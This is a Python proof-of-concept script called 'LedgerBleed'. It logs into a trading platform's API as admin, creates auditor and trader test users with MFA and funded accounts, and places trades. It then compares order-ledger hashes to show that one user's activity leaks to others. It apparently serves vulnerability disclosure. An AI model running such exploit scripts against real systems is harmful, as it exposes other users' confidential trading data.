# === IMPORTS === #

import os
import sys
import time
import pyotp
import requests
from pwn import log
from dotenv import load_dotenv, set_key, unset_key

# === VARIABLES  === #

SECRETS = load_dotenv()

# Load env variables to local variables

URL= os.getenv("IP")
ADMIN_MAIL = os.getenv("ADMIN_MAIL")
ADMIN_PASS = os.getenv("ADMIN_PASS")

# === FUNCTIONS === #

def print_banner():
  print("""
\033[36m ██╗     ███████╗██████╗  ██████╗ ███████╗██████╗ \033[91m██████╗ ██╗     ███████╗███████╗██████╗ \033[0m
\033[36m ██║     ██╔════╝██╔══██╗██╔════╝ ██╔════╝██╔══██╗\033[91m██╔══██╗██║     ██╔════╝██╔════╝██╔══██╗\033[0m
\033[36m ██║     █████╗  ██║  ██║██║  ███╗█████╗  ██████╔╝\033[91m██████╔╝██║     █████╗  █████╗  ██║  ██║\033[0m
\033[36m ██║     ██╔══╝  ██║  ██║██║   ██║██╔══╝  ██╔══██╗\033[91m██╔══██╗██║     ██╔══╝  ██╔══╝  ██║  ██║\033[0m
\033[36m ███████╗███████╗██████╔╝╚██████╔╝███████╗██║  ██║\033[91m██████╔╝███████╗███████╗███████╗██████╔╝\033[0m
\033[36m ╚══════╝╚══════╝╚═════╝  ╚═════╝ ╚══════╝╚═╝  ╚═╝\033[91m╚═════╝ ╚══════╝╚══════╝╚══════╝╚═════╝ \033[0m

                                    \033[95mdesigned by foxploit\033[0m
  """)

def admin_login():
  tokens = []
  admin_progress = log.progress("Trying login on admin account")
  time.sleep(1)
  admin_session = requests.Session()
  r      = admin_session.post(f"http://{URL}:8080/api/login", json={"email": f"{ADMIN_MAIL}", "password": f"{ADMIN_PASS}"})
  if r.status_code == 200:
    csrf = admin_session.cookies.get("gtx_csrf")
    jwt  = admin_session.cookies.get("gtx_session")
    if csrf != None and jwt != None:
      tokens.append(jwt)
      tokens.append(csrf)
      admin_progress.success("\033[92mAdmin Tokens were obtained\033[0m")
    else:
      admin_progress.failure("No Tokens were obtained")
      sys.exit(1)
  else:
    if "MFA_REQUIRED" in r.text:
      TOTP_CODE = os.getenv("TOTP_CODE")
      r           = admin_session.post(f"http://{URL}:8080/api/login", json={"email": f"{ADMIN_MAIL}", "password": f"{ADMIN_PASS}", "totp_code": f"{pyotp.TOTP(TOTP_CODE).now()}"}) # type: ignore
      if r.status_code == 200:
        csrf = admin_session.cookies.get("gtx_csrf")
        jwt  = admin_session.cookies.get("gtx_session")
        if csrf != None and jwt != None:
          tokens.append(jwt)
          tokens.append(csrf)
          admin_progress.success("\033[92mAdmin Tokens were obtained\033[0m")
        else:
          admin_progress.failure("No Tokens were obtained")
          sys.exit(1)
      else:
        admin_progress.failure("Login on admin account failed")
        sys.exit(1)
    else:
      admin_progress.failure("Login on admin account failed")
      sys.exit(1)
  return admin_session, tokens

def create_test_user(admin_session, tokens):
  create_process = log.progress("Creating Auditor Role user")
  time.sleep(1)
  if os.getenv("TOTP") != 'True':
    totp_r = admin_session.post(f"http://{URL}:8080/api/mfa/setup", json={}, headers={"X-CSRF-Token": f"{tokens[1]}"})
    data   = totp_r.json()
    secret = data["secret"]
    set_key("LedgerBleed/.env", "TOTP", f"True")
    os.environ["TOTP"] = "True"
    set_key("LedgerBleed/.env", "TOTP_CODE", f"{secret}")
    os.environ["TOTP_CODE"] = secret
    code   = pyotp.TOTP(secret).now() # type: ignore
    admin_session.post(f"http://{URL}:8080/api/mfa/enable", json={"code": f"{code}"}, headers={"X-CSRF-Token": f"{tokens[1]}"})
    admin_session, tokens = admin_login()
  def check_user_status():
    is_user_created = False
    user_cr = admin_session.get(f"http://{URL}:8080/api/users", headers={"X-CSRF-Token": f"{tokens[1]}"})
    data = user_cr.json()
    for user in data:
      if user["email"] == "ledgerbleed@ledgerbleed.com":
        is_user_created = True
        create_process.success("\033[92mUser LedgerBleed was created successfully\033[0m")
        break
    return is_user_created
  if check_user_status() != True:
    admin_session.post(f"http://{URL}:8080/api/users", json={"display_name": "LedgerBleed", "email": "LedgerBleed@LedgerBleed.com", "password": f"{ADMIN_PASS}", "role": "auditor"}, headers={"X-CSRF-Token": f"{tokens[1]}"})
    if check_user_status() != True:
      create_process.failure("Auditor Role user was not created")
      sys.exit(1)

def create_poc_users(admin_session, tokens):
  create_process = log.progress("Creating PoC users")
  time.sleep(1)
  if os.getenv("TOTP") != 'True':
    totp_r = admin_session.post(f"http://{URL}:8080/api/mfa/setup", json={}, headers={"X-CSRF-Token": f"{tokens[1]}"})
    data   = totp_r.json()
    secret = data["secret"]
    set_key("LedgerBleed/.env", "TOTP", f"True")
    os.environ["TOTP"] = "True"
    set_key("LedgerBleed/.env", "TOTP_CODE", f"{secret}")
    os.environ["TOTP_CODE"] = secret
    code   = pyotp.TOTP(secret).now() # type: ignore
    admin_session.post(f"http://{URL}:8080/api/mfa/enable", json={"code": f"{code}"}, headers={"X-CSRF-Token": f"{tokens[1]}"})
    admin_session, tokens = admin_login()
  def check_user_status(p):
    is_user_created = False
    user_cr = admin_session.get(f"http://{URL}:8080/api/users", headers={"X-CSRF-Token": f"{tokens[1]}"})
    data = user_cr.json()
    for i in range(-1, len(data)):
      if data[i]["email"] == f"poc-{p}@poc-{p}.com":
        is_user_created = True
        break
    return is_user_created
  if check_user_status(1) != True:
    admin_session.post(f"http://{URL}:8080/api/users", json={"display_name": "PoC-1", "email": "PoC-1@PoC-1.com", "password": f"{ADMIN_PASS}", "role": "trader"}, headers={"X-CSRF-Token": f"{tokens[1]}"})
    if check_user_status(1) != True:
      create_process.failure("PoC-1 user was not created")
      sys.exit(1)
  if check_user_status(2) != True:
    admin_session.post(f"http://{URL}:8080/api/users", json={"display_name": "PoC-2", "email": "PoC-2@PoC-2.com", "password": f"{ADMIN_PASS}", "role": "trader"}, headers={"X-CSRF-Token": f"{tokens[1]}"})
    if check_user_status(2) != True:
      create_process.failure("PoC-2 user was not created")
      sys.exit(1)
  create_process.success(f"\033[92mPoC Users (PoC-1 & PoC-2) were created successfully\033[0m")

def Ledger_Bleed_setup(admin_session, tokens):
  ledger_setup_1 = log.progress("Executing PoC Users enviroment setup")

  # PoC 1 Trader Role Setup
  def mfa_setup(PoC_User:int):
    logg = log.progress(f"Enabling MFA for PoC User {PoC_User}")
    PoC_tokens = []
    PoC_session  = requests.Session()
    r = PoC_session.post(f"http://{URL}:8080/api/login", json={"email": f"PoC-{PoC_User}@PoC-{PoC_User}.com", "password": f"{ADMIN_PASS}"})
    if "MFA_REQUIRED" in r.text:
      if os.getenv(f"PoC_{PoC_User}_TOTP_CODE") == None:
        logg.failure("MFA is alredy enabled but no TOTP CODE is saved on local .env")
        sys.exit(1)
      else:
        logg.success("\033[92mMFA already enabled & TOTP CODE is available on local .env\033[0m")
    else:
      PoC_session.post(f"http://{URL}:8080/api/login", json={"email": f"PoC-{PoC_User}@PoC-{PoC_User}.com", "password": f"{ADMIN_PASS}"})
      csrf = PoC_session.cookies.get("gtx_csrf")
      jwt  = PoC_session.cookies.get("gtx_session")
      PoC_tokens.append(jwt)
      PoC_tokens.append(csrf)
      ledger_setup_1.status("Enabling MFA on PoC-1 User")
      secret_data = PoC_session.post(f"http://{URL}:8080/api/mfa/setup", json={}, headers={"X-CSRF-Token": f"{PoC_tokens[1]}"})
      data = secret_data.json()
      secret = data["secret"]
      set_key("LedgerBleed/.env", f"PoC_{PoC_User}_TOTP", f"True")
      os.environ[f"PoC_{PoC_User}_TOTP"] = "True"
      set_key("LedgerBleed/.env", f"PoC_{PoC_User}_TOTP_CODE", f"{secret}")
      os.environ[f"PoC_{PoC_User}_TOTP_CODE"] = secret
      code = pyotp.TOTP(secret).now() # type: ignore
      enable_r = PoC_session.post(f"http://{URL}:8080/api/mfa/enable", json={"code": f"{code}"},  headers={"X-CSRF-Token": f"{PoC_tokens[1]}"})
      if enable_r.status_code != 200:
          logg.failure(f"MFA enable failed for PoC User {PoC_User}: {enable_r.status_code} {enable_r.text}")
          sys.exit(1)
      logg.success(f"\033[92mMFA enabled for PoC User {PoC_User}\033[0m")

  mfa_setup(1)
  mfa_setup(2)

  # Create Client Account

  users = admin_session.get(f"http://{URL}:8080/api/users", headers={"X-CSRF-Token": f"{tokens[1]}"})
  i = 1
  PoC_account_ids = []
  for user in users.json():
    if user["email"] == "poc-1@poc-1.com" or user["email"] == "poc-2@poc-2.com":
      customers = log.progress(f"Creating Customer Account for PoC-{i} User to operate")
      r = admin_session.post(f"http://{URL}:8080/api/customers", json={"customer_code": f"PoC-{i}", "full_name": f"PoC-{i}", "email": f"PoC-{i}@PoC-{i}.com", "user_id": f"{user["id"]}"},  headers={"X-CSRF-Token": f"{tokens[1]}"})
      if "ya asociado a cliente" in r.text:
        accounts = admin_session.get(f"http://{URL}:8080/api/customers", headers={"X-CSRF-Token": f"{tokens[1]}"})
        for account in accounts.json():
          if account["full_name"] == f"PoC-{i}":
              PoC_account_ids.append(account["id"])
              if os.getenv("PoC_1_ACCOUNT_ID") == None:
                if i == 1:
                  set_key("LedgerBleed/.env", f"PoC_1_ACCOUNT_ID", f"{account["id"]}")
                  os.environ["PoC_1_ACCOUNT_ID"] = str(account["id"])
                else:
                  set_key("LedgerBleed/.env", f"PoC_2_ACCOUNT_ID", f"{account["id"]}")
                  os.environ["PoC_2_ACCOUNT_ID"] = str(account["id"])
              customers.success(f"\033[92mAccount is already created -> id:{account["id"]}\033[0m")
      else:
        new_id = int(r.json()["id"])
        PoC_account_ids.append(new_id)
        env_key = "PoC_1_ACCOUNT_ID" if i == 1 else "PoC_2_ACCOUNT_ID"
        set_key("LedgerBleed/.env", env_key, str(new_id))
        os.environ[env_key] = str(new_id)
        customers.success(f"\033[92mCreated id {new_id} account\033[0m")
      i += 1

  # Create Accounts in order to let PoC-1 & PoC-2 Operate

  i = 1
  accounts = admin_session.get(f"http://{URL}:8080/api/customers", headers={"X-CSRF-Token": f"{tokens[1]}"})
  for account in accounts.json():
    if account["customer_code"] == f"PoC-{i}".upper():
      acc = log.progress(f"Creating Trading Account PoC-{i}")
      r = admin_session.post(f"http://{URL}:8080/api/accounts", json={"customer_id": f"{PoC_account_ids[i - 1]}", "account_number": f"PoC-{i}",  "currency": "USD", "cash_balance": 1000000, "max_order_notional": 50000, "max_position_notional": 75000, "max_daily_loss": 5000}, headers={"X-CSRF-Token": f"{tokens[1]}"})
      if "ya existe" in r.text:
        trading_accounts = admin_session.get(f"http://{URL}:8080/api/accounts", headers={"X-CSRF-Token": f"{tokens[1]}"})
        for t_account in trading_accounts.json():
          if t_account["full_name"] == f"PoC-{i}":
            acc.success(f"\033[92mTrading Account is already created -> id: {t_account["id"]}\033[0m")
      else:
        data = r.json()
        acc.success(f"\033[92mTrading Account with id {data["id"]} was created\033[0m")
      i += 1


  ledger_setup_1.success("\033[92mPoC Users enviroment setup successfully created\033[0m")

def Ledger_Bleed():
  poc = log.progress("Executing PoC")
  PoC_1_session = requests.Session()
  PoC_2_session = requests.Session()

  # First Trade values
  trade1 = log.progress("Executing first operation")
  r = PoC_1_session.post(f"http://{URL}:8080/api/login", json={"email": "PoC-1@PoC-1.com", "password": f"{ADMIN_PASS}", "totp_code": f"{pyotp.TOTP(os.getenv("PoC_1_TOTP_CODE")).now()}"}) # type: ignore
  PoC_1_csrf = PoC_1_session.cookies.get("gtx_csrf")
  PoC_1_session.post(f"http://{URL}:8080/api/orders", json={"account_id": os.getenv("PoC_1_ACCOUNT_ID"), "symbol": "BOND1", "side": "BUY", "quantity": 2}, headers={"X-CSRF-Token": f"{PoC_1_csrf}"})
  r = PoC_1_session.get(f"http://{URL}:8080/api/order-ledger/verify", headers={"X-CSRF-Token": f"{PoC_1_csrf}"})
  data = r.json()
  trade1.success(f"\033[92mTrade was successfull\033[0m")
  event_count = data["event_count"]
  last_hash = data["last_hash"]

  # Second Trade values
  trade2 = log.progress("Executing second trade operation")
  PoC_2_session.post(f"http://{URL}:8080/api/login", json={"email": "PoC-2@PoC-2.com", "password": f"{ADMIN_PASS}", "totp_code": f"{pyotp.TOTP(os.getenv("PoC_2_TOTP_CODE")).now()}"}) # type: ignore
  PoC_2_csrf = PoC_2_session.cookies.get("gtx_csrf")
  PoC_2_session.post(f"http://{URL}:8080/api/orders", json={"account_id": os.getenv("PoC_2_ACCOUNT_ID"), "symbol": "BOND1", "side": "BUY", "quantity": 2}, headers={"X-CSRF-Token": f"{PoC_2_csrf}"})
  ledger_session = requests.Session()
  ledger_session.post(f"http://{URL}:8080/api/login", json={"email": "LedgerBleed@LedgerBleed.com", "password": f"{ADMIN_PASS}"}) # type: ignore
  ledger_csrf = ledger_session.cookies.get("gtx_csrf")
  r = ledger_session.get(f"http://{URL}:8080/api/order-ledger/verify", headers={"X-CSRF-Token": f"{ledger_csrf}"})
  data = r.json()
  trade2.success(f"\033[92mTrade was successfull\033[0m")
  time.sleep(1)
  poc.success(f"\033[92mProbed PoC: First trade values \033[93m{event_count} \033[92m& \033[93m{last_hash} \033[92m-> Post second Trade values -> \033[36m{data["event_count"]} \033[92m& \033[36m{data["last_hash"]}\033[0m")

if __name__ == "__main__":
  try:
    print_banner()
    admin_session, tokens = admin_login()
    time.sleep(1)
    create_test_user(admin_session, tokens)
    time.sleep(1)
    create_poc_users(admin_session, tokens)
    time.sleep(1)
    Ledger_Bleed_setup(admin_session, tokens)
    time.sleep(1)
    Ledger_Bleed()
  except (KeyError, TypeError):
    log.failure("Previous .env key are present on .env file, the programm will proceed to clean them")
    for k in ("TOTP", "TOTP_CODE", "PoC_1_TOTP", "PoC_1_TOTP_CODE", "PoC_2_TOTP", "PoC_2_TOTP_CODE", "PoC_1_ACCOUNT_ID", "PoC_2_ACCOUNT_ID"):
        unset_key("LedgerBleed/.env", k)
        os.environ.pop(k, None)
    SECRETS = load_dotenv()
    time.sleep(1)
    admin_session, tokens = admin_login()
    time.sleep(1)
    create_test_user(admin_session, tokens)
    time.sleep(1)
    create_poc_users(admin_session, tokens)
    time.sleep(1)
    Ledger_Bleed_setup(admin_session, tokens)
    time.sleep(1)
    Ledger_Bleed()
